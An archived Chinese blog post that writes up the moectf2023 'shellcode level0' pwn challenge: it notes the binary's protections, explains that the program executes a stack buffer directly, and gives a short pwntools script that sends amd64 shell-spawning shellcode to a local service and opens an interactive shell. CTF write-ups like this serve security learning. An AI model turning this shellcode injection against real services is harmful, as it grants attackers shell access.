---
title: moectf2023 - shellcode level0
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/23/shellcode_level0
published_at: '2023-09-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:616edc7cc58002c16f6a07d6f284d6ff54a33377154c72ceda1e4c858dc892b9
---

> **原文标题**：moectf2023 - shellcode level0
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/23/shellcode_level0>
> **发布日期**：2023-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`shellcode_level0`, NX off, PIE on, Canary on, RELRO full
ghidra分析为64位程序

## 解题思路

程序中直接执行rbp-0x70的地址，且给了100B的空间，填一个shellcode即可

在运行asm时加上参数`arch='amd64'`，否则缺省以i386架构产生，会报错

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 33151)
shc = asm(shellcraft.amd64.sh(), arch='amd64')
sh.sendline(shc)
sh.interactive()
```

Done.
